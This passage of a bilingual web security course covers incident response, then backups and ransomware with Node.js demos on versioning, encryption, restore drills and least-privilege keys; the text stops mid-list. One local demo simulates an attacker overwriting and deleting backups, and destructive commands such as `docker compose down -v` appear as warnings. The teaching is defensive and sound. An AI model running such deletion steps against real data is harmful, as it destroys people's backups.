<div class="kv"><span class="k">Containment (Cách ly sự cố)</span><span class="v">Hành động chặn đứng thiệt hại đang diễn ra (khoá tài khoản, chặn IP, tạm ngắt tuyến lỗi, cô lập container) với phạm vi ảnh hưởng nhỏ nhất cần thiết.</span></div>
<div class="kv"><span class="k">Evidence Preservation &amp; SHA-256 (Giữ bằng chứng &amp; Mã băm toàn vẹn)</span><span class="v">Xuất log và trạng thái máy trước khi thay đổi/khởi động lại, rồi cất mã băm SHA-256 ở nơi kẻ xâm nhập không ghi đè được (máy sạch khác, kênh sự cố, tệp đã ký hoặc kho WORM/Object Lock) để phát hiện mọi sửa đổi về sau.</span></div>
<div class="kv"><span class="k">Zero-Downtime Key Rotation — <code>kid</code> (Xoay khoá không gián đoạn)</span><span class="v">Gắn mã khoá <code>kid</code> vào token, tạm thời xác minh song song khoá cũ và mới trong cửa sổ chuyển tiếp rồi mới gỡ khoá cũ.</span></div>
<div class="kv"><span class="k">Emergency Revocation (Thu hồi khẩn cấp)</span><span class="v">Gỡ ngay lập tức khoá ký bị nghi lộ hoặc tăng <code>sessionVersion</code> để toàn bộ token bị đánh cắp lập tức nhận <code>401</code>.</span></div>
<div class="kv"><span class="k">MTTD / MTTC / MTTR (Thời gian phát hiện / cách ly / khôi phục)</span><span class="v">Ba chỉ số cốt lõi đo tốc độ phản ứng sự cố từ lúc tấn công/cảnh báo tới khi chặn chảy máu và phục hồi dịch vụ.</span></div>
<div class="kv"><span class="k">Blameless Post-Mortem (Rút kinh nghiệm không đổ lỗi)</span><span class="v">Buổi rà soát sau sự cố tập trung tìm nguyên nhân gốc hệ thống (5 Whys) và rào chắn tự động thay vì truy trách nhiệm cá nhân.</span></div>
<div class="kv"><span class="k">Runbook / Playbook (Sổ tay xử lý sự cố)</span><span class="v">Danh sách bước làm ngắn gọn, đã viết sẵn và diễn tập trước giúp người trực thao tác chuẩn xác khi áp lực cao.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Luôn giữ đúng thứ tự kỷ luật khi có sự cố: <strong>Giữ bằng chứng (SHA-256) &rarr; Cách ly có mục tiêu &rarr; Xoay khoá &amp; Vá tận gốc &rarr; Khôi phục &amp; Thông báo &rarr; Rút kinh nghiệm không đổ lỗi</strong> — tuyệt đối không mở màn bằng <code>docker compose down -v</code>.</li>
<li>Chọn bậc cách ly có phạm vi ảnh hưởng nhỏ nhất đủ chặn chảy máu: khoá tài khoản + tăng <code>sessionVersion</code>, chặn IP và công tắc ngắt riêng tuyến lỗi giúp dừng rò rỉ trong khi tính năng khác vẫn chạy mượt.</li>
<li>Phân biệt rõ <strong>xoay khoá định kỳ không gián đoạn</strong> (<code>kid</code> song song, không văng đăng xuất) với <strong>thu hồi khẩn cấp</strong> (gỡ ngay khoá lộ và vô hiệu phiên ngay lập tức), và luôn kiểm thử chắc chắn khoá cũ đã chết.</li>
<li>Duy trì <strong>danh mục bí mật (Secret Inventory)</strong> từ ngày bình thường — biết rõ từng khoá nằm ở đâu và cách xoay không cần build lại sẽ rút ngắn thời gian ứng phó từ nhiều ngày xuống vài chục phút.</li>
<li>Thông báo minh bạch sau khi xác minh sự thật: nói rõ cái gì lộ, cái gì không, đã xử lý gì và người dùng cần làm gì — không giấu sự cố, không lọt bí mật nội bộ và không hứa bừa "100% an toàn".</li>
<li>Mọi buổi post-mortem phải tạo ra rào chắn kỹ thuật có người phụ trách, hạn chót và bài test tự động. Học tiếp <a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">Bài 9.4</a> và tham khảo các khoá liên quan: <a href="/courses/incident-response">Incident Response &amp; SRE On-call</a>, <a href="/courses/privacy-data-law">Privacy &amp; Data Protection Law</a>, <a href="/courses/blue-team-siem">Blue Team: Detection, SIEM &amp; Forensics</a>, <a href="/courses/docker">Docker</a> và <a href="/courses/spring-boot">Spring Boot</a>.</li>
</ul>

<a class="link-card" href="https://csrc.nist.gov/pubs/sp/800/61/r3/final" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">NIST SP 800-61 Rev. 3 — Khuyến nghị xử lý sự cố an ninh mạng</span><span class="lc-sub">Tài liệu chuẩn mực của NIST hướng dẫn xây dựng quy trình chuẩn bị, cách ly, khôi phục và cải tiến sau sự cố.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — A09 Security Logging and Alerting Failures</span><span class="lc-sub">Tài liệu chính thức OWASP Top 10:2025 giải thích vì sao log, cảnh báo và xử lý sự cố kịp thời gắn chặt với nhau.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">OWASP Secrets Management Cheat Sheet</span><span class="lc-sub">Hướng dẫn thực chiến lập danh mục bí mật, xoay khoá an toàn và tránh đóng cứng khoá vào bản dựng.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🪪</span>
  <span class="lc-body"><span class="lc-title">OWASP Session Management Cheat Sheet</span><span class="lc-sub">Tài liệu chuẩn về thu hồi phiên phía máy chủ, đăng xuất mọi thiết bị và chặn dùng lại token bị đánh cắp.</span></span>
</a>
<a class="link-card" href="https://sre.google/sre-book/postmortem-culture/" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Sách Google SRE — Văn hoá Postmortem không đổ lỗi</span><span class="lc-sub">Tài liệu kinh điển về cách tổ chức rút kinh nghiệm sau sự cố để nâng cấp hệ thống thay vì làm nhân sự sợ hãi giấu lỗi.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/crypto.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Tài liệu chính thức Node.js — node:crypto</span><span class="lc-sub">Tham chiếu tạo mã băm bằng chứng SHA-256, ký HMAC-SHA256 và so sánh thời gian hằng số bằng timingSafeEqual.</span></span>
</a>
</div>
`,
    },
    {
      title: "9.4 — Backups and ransomware thinking|||9.4 — Sao lưu và tư duy chống mã độc tống tiền",
      slug: "sec-9-4-sao-luu",
      type: "LESSON",
      isFreePreview: true,
      description: "Chọn RPO/RTO, giữ bản sao ngoại tuyến hoặc bất biến, mã hoá và diễn tập khôi phục để mã độc tống tiền hay một lệnh xoá nhầm không lấy mất dữ liệu.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 9 · Lesson 9.4 · Backups and ransomware</span>
<h2>A backup you have never restored is still only a hope</h2>
<p class="lead">If the whole database on your VPS were deleted or locked for ransom tonight, how far back could you recover, how long would it take, and how do you know in advance that it works? After this lesson you can run 6 small experiments: see why "sync" is not backup, encrypt and verify a copy, run a restore drill, and stop an attacker who owns your server from deleting the backups too.</p>

<h3>1. What a backup is, and the two numbers to decide first: RPO and RTO</h3>
<p>Everyday picture: you make a certified copy of your degree and keep it at your parents' house. If the original burns, you still have a copy that is <strong>somewhere else</strong>, <strong>does not change with the original</strong>, and is <strong>readable</strong>. A software <strong>backup</strong> needs exactly those three things. <strong>Restore</strong> is the reverse direction: bringing live data back from the copy.</p>
<p>In <a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Lesson 9.3</a> you learned containment and key rotation. The "recover" step of that process only works if you prepared on an ordinary day. Before writing any script, answer two questions:</p>
<div class="kv-grid">
<div class="kv"><span class="k">RPO — Recovery Point Objective</span><span class="v">"At most how many hours of data may we lose?" With an RPO of 24 hours a nightly backup is enough; with 5 minutes it is not.</span></div>
<div class="kv"><span class="k">RTO — Recovery Time Objective</span><span class="v">"How long may the site stay down?" You can only measure it by restoring for practice and timing it.</span></div>
</div>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">02:00</span><span class="lz-t">Last backup</span><span class="lz-d">Cron (a command scheduler) creates the nightly copy.</span></div>
<div class="lz-step"><span class="lz-k">15:00</span><span class="lz-t">Incident</span><span class="lz-d">Data is deleted. Orders from 02:00 to 15:00 are in no backup: 13 hours really lost (compare with RPO).</span></div>
<div class="lz-step"><span class="lz-k">19:00</span><span class="lz-t">Site is back</span><span class="lz-d">Find the file, download, load, check, reopen: 4 hours down (compare with RTO).</span></div>
</div>
<p>A university scenario: your SWP391 team keeps the database on one member's machine. Just before the defence, that person spills water on the laptop. The code is on Git, but the demo data typed in over a week is not. That is an RPO of "one week" that nobody chose on purpose.</p>
<p>Attackers are not the only thing that destroys data:</p>
<table><thead><tr><th>What happens</th><th>Example</th><th>Property your backup needs</th></tr></thead><tbody>
<tr><td>A person deletes by mistake</td><td><code>DELETE</code> without <code>WHERE</code>, command run on the wrong machine</td><td>Several versions over time</td></tr>
<tr><td>Software writes bad data</td><td>A migration (schema-changing script) ruins a column</td><td>A copy from before the deploy</td></tr>
<tr><td>The whole machine is gone</td><td>Disk failure, locked VPS account</td><td>Kept elsewhere, under another account</td></tr>
<tr><td>An attacker owns the machine</td><td>Ransomware, destructive deletion</td><td>The compromised machine <strong>cannot</strong> change or delete backups</td></tr>
</tbody></table>

<h3>2. Ransomware thinking: the attacker goes after your way back</h3>
<p><strong>Ransomware</strong> is software that encrypts your data and demands money for the decryption key. Picture a burglar who does not carry your safe away but changes its lock and sells you the new key. Encryption itself is not bad (you will use it in section 6); what matters is <em>who holds the key</em>.</p>
<p>The <strong>MITRE ATT&amp;CK</strong> catalogue of attacker techniques lists two separate behaviours: <code>T1486 Data Encrypted for Impact</code> and <code>T1490 Inhibit System Recovery</code> (destroying the ability to recover, such as deleting backups). So assume the attacker <strong>looks for your backups first</strong>.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Get in</span><span class="lz-d">Leaked password, database port open to the Internet, unpatched hole, malicious attachment.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Explore and escalate</span><span class="lz-d">Read <code>.env</code> and cron scripts, find keys to the backup store.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Steal data</span><span class="lz-d">Many groups copy data out and threaten to publish it (double extortion).</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Destroy the way back</span><span class="lz-d">Delete or encrypt every backup the compromised machine can reach.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Encrypt and demand</span><span class="lz-d">Only now does the victim find out.</span></div>
</div>
<p><strong>Real incident — WannaCry, May 2017:</strong> ransomware that spread by itself between Windows machines through a hole in the SMBv1 file-sharing protocol (<code>CVE-2017-0144</code>). Microsoft had released the patch (MS17-010) in March 2017, before the outbreak. Defence: patch in time, close services that need not be open, and keep a copy an infected machine cannot reach.</p>
<p><strong>What if you pay?</strong> Nothing guarantees you get a working key, and data already copied out stays in their hands. Before giving up, the <strong>No More Ransom</strong> project offers free decryption tools for <em>some</em> ransomware families. Backups only solve data loss, <strong>not</strong> data exposure.</p>

<h3>3. "Sync" is not backup (Demo 1)</h3>
<p>Setup: Node 22.16 or newer (Demos 2 and 3 use the <code>backup</code> function of <code>node:sqlite</code>; available from 22.16 or 23.8). Create the folder <code>chay/sec-9-4-sao-luu/</code>, type each file and run it. Every script only touches files in a temporary folder it creates itself. On Node 22 you may also see an <code>ExperimentalWarning</code> line — that is normal.</p>
<p>A <strong>mirror</strong> keeps the destination identical to the source. A <strong>versioned backup</strong> creates a new copy each time and leaves old ones untouched.</p>
<pre><code class="language-javascript">// Demo 1: a "synced" copy versus versioned copies. Only touches files in a temp folder the script creates.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const root = fs.mkdtempSync(path.join(os.tmpdir(), 'bk-demo1-'));
const live = path.join(root, 'live');
const mirror = path.join(root, 'mirror');
const versions = path.join(root, 'versions');
for (const dir of [live, versions]) fs.mkdirSync(dir);
fs.writeFileSync(path.join(live, 'grades.csv'), 'SE001,8.5&#92;nSE002,9.0&#92;n');

function syncMirror() {                       // "sync": destination mirrors the source
  fs.rmSync(mirror, { recursive: true, force: true });
  fs.cpSync(live, mirror, { recursive: true });
}
function snapshot(name) {                     // a new folder every time
  fs.cpSync(live, path.join(versions, name), { recursive: true, errorOnExist: true, force: false });
}
const read = (...p) =&gt; {
  const file = path.join(root, ...p);
  return fs.existsSync(file) ? JSON.stringify(fs.readFileSync(file, 'utf8')) : '(missing)';
};

syncMirror();
snapshot('mon');
console.log('Mon  live     :', read('live', 'grades.csv'));

// Tuesday: someone runs the wrong script and overwrites the grades with garbage
fs.writeFileSync(path.join(live, 'grades.csv'), 'undefined,undefined&#92;n');
syncMirror();                                 // the sync cron runs right on schedule
snapshot('tue');

console.log('Tue  live     :', read('live', 'grades.csv'));
console.log('Tue  mirror   :', read('mirror', 'grades.csv'));
console.log('Tue  ver/mon  :', read('versions', 'mon', 'grades.csv'));
console.log('Tue  ver/tue  :', read('versions', 'tue', 'grades.csv'));
fs.rmSync(root, { recursive: true, force: true });</code></pre>
<pre><code class="language-bash">node chay/sec-9-4-sao-luu/01-sync-is-not-backup.mjs</code></pre>
<div class="out">Mon  live     : "SE001,8.5&#92;nSE002,9.0&#92;n"
Tue  live     : "undefined,undefined&#92;n"
Tue  mirror   : "undefined,undefined&#92;n"
Tue  ver/mon  : "SE001,8.5&#92;nSE002,9.0&#92;n"
Tue  ver/tue  : "undefined,undefined&#92;n"</div>
<p>The mirror <em>faithfully</em> copied the disaster. Only the <code>mon</code> copy saves you. Note that <code>ver/tue</code> is broken too: keeping just the newest copy is not enough; you must keep copies <strong>long enough</strong> to still have one from before the incident (or from before the attacker got in — possibly many days before you noticed). How long you keep them is called <strong>retention</strong>, for example 7 daily, 4 weekly and a few monthly copies.</p>
<table><thead><tr><th>What you have</th><th>Saves you from</th><th>Does not save you from</th></tr></thead><tbody>
<tr><td>RAID (several disks acting as one)</td><td>One disk failing</td><td>Mistakes and malware: written to every disk</td></tr>
<tr><td>Replica (a standby database that copies the primary)</td><td>The primary dying</td><td><code>DROP TABLE</code> is replicated too</td></tr>
<tr><td>Docker volume (disk area Docker keeps for a container)</td><td>Removing and recreating the container</td><td><code>docker compose down -v</code>, losing the VPS</td></tr>
<tr><td>Pushed Git repository</td><td>Source code</td><td>Database, user uploads, <code>.env</code></td></tr>
<tr><td>Disk snapshot in the same VPS account</td><td>Quick rollback</td><td>The account being hijacked or locked</td></tr>
</tbody></table>

<h3>4. The 3-2-1 rule and offline copies</h3>
<p>The UK National Cyber Security Centre (NCSC) describes the <strong>3-2-1</strong> rule: at least <strong>3</strong> copies, on <strong>2</strong> devices, with <strong>1</strong> offsite. NCSC also points out that 3-2-1 alone does <em>not</em> require any copy to be offline. So they add a rule: keep at least one backup <strong>offline</strong> (not connected to the running system) at any time, so one incident cannot reach every copy at once.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Copy 1 · live data</span><span class="lz-v">PostgreSQL serving the site on the VPS.</span></div>
<div class="lz-layer"><span class="lz-k">Copy 2 · near, fast to restore</span><span class="lz-v">A dump (database export) on another disk or machine. An attacker on the VPS may reach it.</span></div>
<div class="lz-layer"><span class="lz-k">Copy 3 · far, undeletable</span><span class="lz-v">Object storage (cloud file store) in a separate account, with delete protection on.</span></div>
<div class="lz-layer"><span class="lz-k">Offline copy</span><span class="lz-v">A removable drive: plug in, copy, unplug. With no cable, malware cannot get there.</span></div>
</div>
<p>Three words that get mixed up:</p>
<ul>
<li><strong>Offsite</strong>: protects against fire and hardware failure. It may still be deletable over the network.</li>
<li><strong>Offline (also called air gap)</strong>: currently not connected. A drive that has been unplugged. The cost: a person must do it regularly.</li>
<li><strong>Immutable</strong>: still on the network, but the store refuses overwrite and delete for a set period.</li>
</ul>
<p>Two examples of immutable storage, per their official documentation. <strong>Amazon S3 Object Lock</strong> (requires versioning): in <em>compliance mode</em> no user, not even the account root, can overwrite or delete a locked version; in <em>governance mode</em> users with special permissions still can. <strong>Cloudflare R2 bucket locks</strong> block deletion and overwrite for the configured period, but lock rules can be removed through the dashboard, wrangler or the API — so a key living on the web server must never be allowed to edit bucket configuration.</p>
<p>Be careful when trying immutability: a long lock in the strictest mode means you cannot delete either, and you keep paying for storage. Experiment with a short period on a separate bucket.</p>

<h3>5. The attacker's view: the web server must not be able to delete backups (Demo 4)</h3>
<div class="callout danger"><p><strong>Ethics rule:</strong> every attack experiment in this lesson runs only against a test app you wrote yourself, on <code>127.0.0.1</code>. Never try it on someone else's machine or storage, not even "just to look".</p></div>
<p>The familiar backup script lives on the VPS and holds an all-powerful key to the store. Whoever takes over the VPS reads that key. The demo builds a tiny HTTP "store", first with a key that can do everything, then with one that can only <strong>create</strong>.</p>
<pre><code class="language-javascript">// Demo 4: a local backup store on 127.0.0.1. VULNERABLE: the web server holds an all-powerful key.
// FIXED: the web server key may only CREATE, never overwrite or delete.
import http from 'node:http';

const PORT = 18594;
const BASE = &#96;http://127.0.0.1:&#36;{PORT}/backups/&#96;;

async function run(title, policy) {
  const store = new Map([['db-mon.enc', 'data-mon'], ['db-tue.enc', 'data-tue']]);
  const server = http.createServer(async (req, res) =&gt; {
    const name = req.url.split('/').pop();
    const role = policy[req.headers.authorization] ?? [];
    let body = '';
    for await (const chunk of req) body += chunk;
    const action = req.method === 'DELETE' ? 'delete'
      : req.method === 'PUT' ? (store.has(name) ? 'overwrite' : 'create') : 'read';
    if (!role.includes(action)) { res.writeHead(403).end(action + ' denied'); return; }
    if (action === 'delete') store.delete(name);
    else if (action !== 'read') store.set(name, body);
    res.writeHead(200).end(action + ' ok');
  });
  await new Promise((done) =&gt; server.listen(PORT, '127.0.0.1', done));

  console.log(title);
  // The attacker owns the web server, so holds exactly the key the web server holds
  const stolen = { authorization: 'web-server-key', connection: 'close' };
  const attempts = [
    ['PUT', 'db-wed.enc', 'data-wed'],
    ['PUT', 'db-mon.enc', 'ENCRYPTED-BY-ATTACKER'],
    ['DELETE', 'db-tue.enc'],
  ];
  for (const [method, name, body] of attempts) {
    const res = await fetch(BASE + name, { method, headers: stolen, body });
    console.log(&#96;  &#36;{method.padEnd(6)} &#36;{name} -&gt; &#36;{res.status} &#36;{await res.text()}&#96;);
  }
  console.log('  left:', JSON.stringify(Object.fromEntries(store)));
  await new Promise((done) =&gt; server.close(done));
}

await run('VULNERABLE (one key can do everything)', {
  'web-server-key': ['create', 'overwrite', 'delete', 'read'],
});
await run('FIXED (web server key is create-only)', {
  'web-server-key': ['create'],
  'restore-key-kept-offline': ['read'],
});</code></pre>
<pre><code class="language-bash">node chay/sec-9-4-sao-luu/04-delete-guard.mjs</code></pre>
<div class="out">VULNERABLE (one key can do everything)
  PUT    db-wed.enc -&gt; 200 create ok
  PUT    db-mon.enc -&gt; 200 overwrite ok
  DELETE db-tue.enc -&gt; 200 delete ok
  left: {"db-mon.enc":"ENCRYPTED-BY-ATTACKER","db-wed.enc":"data-wed"}
FIXED (web server key is create-only)
  PUT    db-wed.enc -&gt; 200 create ok
  PUT    db-mon.enc -&gt; 403 overwrite denied
  DELETE db-tue.enc -&gt; 403 delete denied
  left: {"db-mon.enc":"data-mon","db-tue.enc":"data-tue","db-wed.enc":"data-wed"}</div>
<p>In the vulnerable run, <code>db-mon.enc</code> is overwritten with junk and <code>db-tue.enc</code> disappears. In the fixed run both get <code>403</code>. This is <strong>least privilege</strong> applied to backups. The read key used for restoring is stored separately, not on the VPS.</p>
<p>One difference from real life: the demo itself distinguishes "create" from "overwrite". Many real stores put both under one write permission (in S3, <code>s3:PutObject</code> allows writing over an existing name). So do not rely on IAM (the cloud provider's permission system) alone: enable versioning with delete protection, or use a <strong>pull</strong> model: a separate backup machine comes and fetches the data, while the VPS has no path back to it.</p>
<p><strong>Where is this configured in real life?</strong> With Cloudflare R2, <code>rclone</code> reads the key from its configuration file (<code>rclone config</code> creates a remote; <code>rclone config file</code> shows where the file is). That key is an API token you create in the R2 dashboard. According to the R2 documentation, the narrowest level that can write is <strong>Object Read &amp; Write</strong> (read, write, list, limited to chosen buckets); <strong>there is no "create-only" level</strong>, so this key can still overwrite and delete. What stops that is a rule on the bucket, not the key:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">The script's key on the VPS</span><span class="lz-v">Only the backup buckets; enough to upload and check the destination. Must not edit bucket configuration.</span></div>
<div class="lz-layer"><span class="lz-k">Rule on the bucket</span><span class="lz-v">R2 bucket lock, or S3 Object Lock: refuses delete and overwrite during retention, even if the key may write.</span></div>
<div class="lz-layer"><span class="lz-k">Store administrator account</span><span class="lz-v">Sets and removes rules. Two-factor authentication on; its login never lives on the VPS.</span></div>
</div>
<p>With S3 you write an IAM policy for the key: allow <code>s3:PutObject</code>, not <code>s3:DeleteObject</code>. Do not assume <code>PutObject</code> alone is enough: <code>rclone copy</code> also checks the destination before and after uploading, so it may need list (<code>s3:ListBucket</code>) and read (<code>s3:GetObject</code>) permission too. For object-level R2 tokens, the rclone documentation says you may need <code>no_check_bucket = true</code> in the remote. The lesson did not test against a real store, so <strong>you must test with that exact key</strong>: upload a new file (must work), then try to delete it and to overwrite it with different content (must be refused, or the old version must survive).</p>
<div class="note-ct"><p><strong>From a real student project (14/11/2026):</strong> while a course was being written, it was found that the "complete" route of an upload flow accepted a <code>key</code> (object name in storage) not belonging to the caller, so the cron that cleans expired pending rows <em>could</em> delete another person's file. It was reproduced in a lab, no exploitation was seen on production, and it was fixed with an ownership check. Lesson for backups: hackers are not the only ones who delete data — every piece of code with delete permission is a path to data loss.</p></div>

<h3>6. Encrypt the backup and check it was not modified (Demo 2)</h3>
<p>A backup contains all your users' data. Leaving it in plaintext creates one more place to leak from. Three tools:</p>
<ul>
<li><strong>AES-256-GCM</strong>: an encryption algorithm with an <strong>auth tag</strong>. One wrong bit and decryption fails.</li>
<li><strong>IV (initialisation vector)</strong>: 12 random bytes, new for every backup; it need not be secret. Reusing an IV with the same key breaks GCM.</li>
<li><strong>SHA-256</strong>: the file's "fingerprint". Record it in a <strong>manifest</strong> so you know the downloaded file is the one you made.</li>
</ul>
<p>New syntax in the code: <code>await</code> works outside any function because a <code>.mjs</code> file is an ES module. <code>buf.subarray(0, 12)</code> takes the first 12 bytes without copying; for example <code>Buffer.from('abcd').subarray(0, 2).toString()</code> gives <code>'ab'</code>.</p>
<pre><code class="language-javascript">// Demo 2: back up SQLite, ENCRYPT (AES-256-GCM), record SHA-256, then detect a modified copy.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createCipheriv, createDecipheriv, createHash, randomBytes } from 'node:crypto';
import { DatabaseSync, backup } from 'node:sqlite';

const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'bk-demo2-'));
const db = new DatabaseSync(path.join(dir, 'shop.db'));
db.exec('CREATE TABLE orders (id INTEGER PRIMARY KEY, email TEXT, total INTEGER)');
const insert = db.prepare('INSERT INTO orders (email, total) VALUES (?, ?)');
for (let i = 1; i &lt;= 500; i++) insert.run(&#96;user&#36;{i}@example.test&#96;, i * 1000);

// 1) take a consistent copy with SQLite's backup API (do not copy an open file)
const plainFile = path.join(dir, 'snapshot.db');
await backup(db, plainFile);
db.close();

// 2) encrypt. A REAL key must live off the server; generated here for the demo.
const key = randomBytes(32);
const iv = randomBytes(12);                    // a fresh iv for every backup
const plain = fs.readFileSync(plainFile);
const cipher = createCipheriv('aes-256-gcm', key, iv);
const body = Buffer.concat([cipher.update(plain), cipher.final()]);
const packed = Buffer.concat([iv, cipher.getAuthTag(), body]);
fs.writeFileSync(path.join(dir, 'snapshot.db.enc'), packed);
fs.rmSync(plainFile);                          // do not leave the plaintext behind

const sha256 = (buf) =&gt; createHash('sha256').update(buf).digest('hex');
const manifest = { sha256: sha256(packed), rows: 500 };

function decrypt(buf) {
  const d = createDecipheriv('aes-256-gcm', key, buf.subarray(0, 12), { authTagLength: 16 });
  d.setAuthTag(buf.subarray(12, 28));
  return Buffer.concat([d.update(buf.subarray(28)), d.final()]);
}
function check(label, buf) {
  const hashOk = sha256(buf) === manifest.sha256;
  let decryptResult = 'OK';
  try { decrypt(buf); } catch (error) { decryptResult = 'FAIL: ' + error.message; }
  console.log(&#96;&#36;{label}: hash=&#36;{hashOk ? 'match' : 'MISMATCH'} decrypt=&#36;{decryptResult}&#96;);
}

console.log('email visible in encrypted file:', packed.includes('user1@example.test'));
check('good copy    ', packed);
const tampered = Buffer.from(packed);
tampered[100] ^= 1;                            // flip exactly 1 bit
check('tampered copy', tampered);
check('truncated    ', packed.subarray(0, packed.length - 4096));
fs.rmSync(dir, { recursive: true, force: true });</code></pre>
<pre><code class="language-bash">node chay/sec-9-4-sao-luu/02-backup-verify.mjs</code></pre>
<div class="out">email visible in encrypted file: false
good copy    : hash=match decrypt=OK
tampered copy: hash=MISMATCH decrypt=FAIL: Unsupported state or unable to authenticate data
truncated    : hash=MISMATCH decrypt=FAIL: Unsupported state or unable to authenticate data</div>
<p>User emails are no longer readable in the file; a flipped bit or a cut-off tail is detected. Three things to remember in real work:</p>
<ul>
<li><strong>Lose the key and you lose the backup.</strong> Keep it in a password manager or secret vault, plus one offline copy. Do not let it exist only in the <code>.env</code> of that same VPS.</li>
<li>Store the manifest apart from the file. Someone who can edit both simply recomputes SHA-256. The auth tag stops people <em>without the key</em>, not people with it.</li>
<li>A matching hash only says "same as when it was made". If it was junk then, junk still matches. You must restore to find out.</li>
</ul>
<p>In practice people rarely write the encryption themselves; they use existing tools (such as <code>gpg</code>, or backup tools with built-in encryption). The demo shows what those tools do.</p>

<h3>7. Restore drill: question the data, not the file name (Demo 3)</h3>
<p>A <strong>restore drill</strong> is like a fire drill: do it when nothing is burning so your hands know what to do when something is. All four files below "exist" and end in <code>.db</code>. The <code>drill</code> function restores into a new place, then asks: does it open, what does <code>integrity_check</code> (SQLite's structural self-check) say, how old is the newest order compared with the RPO, and is any order orphaned (its user is missing)?</p>
<pre><code class="language-javascript">// Demo 3: restore drill. "A backup file exists" proves nothing; open it and question the data.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { DatabaseSync, backup } from 'node:sqlite';

const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'bk-demo3-'));
const file = (name) =&gt; path.join(dir, name);
const now = Date.parse('2026-12-06T09:00:00Z');   // fixed fake clock so the output is stable
const HOUR = 3_600_000;

const db = new DatabaseSync(file('prod.db'));
db.exec('CREATE TABLE users (id INTEGER PRIMARY KEY, email TEXT)');
db.exec('CREATE TABLE orders (id INTEGER PRIMARY KEY, user_id INTEGER, created_at INTEGER)');
db.exec("INSERT INTO users VALUES (1,'an@example.test'), (2,'binh@example.test')");
const add = db.prepare('INSERT INTO orders (user_id, created_at) VALUES (?, ?)');
for (let h = 30; h &gt;= 1; h--) add.run(1 + (h % 2), now - h * HOUR);

await backup(db, file('good.db'));                 // good copy
fs.writeFileSync(file('empty.db'), '');            // broken cron: 0-byte file
fs.writeFileSync(file('error.db'), 'pg_dump: error: connection refused&#92;n');
const old = new DatabaseSync(file('stale.db'));    // stale copy: stopped updating 20 hours ago
old.exec(&#96;ATTACH '&#36;{file('good.db')}' AS g&#96;);
old.exec('CREATE TABLE users AS SELECT * FROM g.users');
old.exec(&#96;CREATE TABLE orders AS SELECT * FROM g.orders WHERE created_at &lt;= &#36;{now - 20 * HOUR}&#96;);
old.close();
db.close();

const RPO_HOURS = 6;                               // we accept losing at most 6 hours of data

function drill(name) {
  const started = performance.now();
  const target = file('restore-' + name);          // NEVER restore on top of prod
  const problems = [];
  let rows = 0;
  try {
    fs.copyFileSync(file(name), target);
    const r = new DatabaseSync(target, { readOnly: true });
    try {
      const integrity = r.prepare('PRAGMA integrity_check').get().integrity_check;
      if (integrity !== 'ok') problems.push('integrity: ' + integrity);
      rows = r.prepare('SELECT count(*) AS n FROM orders').get().n;
      const newest = r.prepare('SELECT max(created_at) AS t FROM orders').get().t;
      const ageHours = (now - newest) / HOUR;
      if (ageHours &gt; RPO_HOURS) problems.push(&#96;newest order is &#36;{ageHours}h old &gt; RPO &#36;{RPO_HOURS}h&#96;);
      const orphan = r.prepare(
        'SELECT count(*) AS n FROM orders WHERE user_id NOT IN (SELECT id FROM users)').get().n;
      if (orphan) problems.push(&#96;&#36;{orphan} orders without a user&#96;);
    } finally { r.close(); }
  } catch (error) { problems.push(error.message); }
  const ms = performance.now() - started;
  const verdict = problems.length ? 'FAIL' : 'PASS';
  console.log(&#96;&#36;{verdict} &#36;{name.padEnd(9)} size=&#36;{String(fs.statSync(file(name)).size).padStart(5)} rows=&#36;{rows} under1s=&#36;{ms &lt; 1000}&#96;);
  for (const p of problems) console.log('     - ' + p);
  return verdict;
}

const results = ['good.db', 'empty.db', 'error.db', 'stale.db'].map(drill);
console.log(&#96;passed &#36;{results.filter((v) =&gt; v === 'PASS').length}/&#36;{results.length}&#96;);
fs.rmSync(dir, { recursive: true, force: true });</code></pre>
<pre><code class="language-bash">node chay/sec-9-4-sao-luu/03-restore-drill.mjs</code></pre>
<div class="out">PASS good.db   size=12288 rows=30 under1s=true
FAIL empty.db  size=    0 rows=0 under1s=true
     - no such table: orders
FAIL error.db  size=   35 rows=0 under1s=true
     - file is not a database
FAIL stale.db  size=12288 rows=11 under1s=true
     - newest order is 20h old &gt; RPO 6h
passed 1/4</div>
<p>Only one of four passes. The scariest is <code>stale.db</code>: same size as the good one, opens fine, structurally healthy — but missing the 19 newest orders. A "is the file bigger than 0 bytes" check would let it through.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Fetch from the remote store</span><span class="lz-d">The same path you would use in a real emergency, with the separately kept restore key.</span></div>
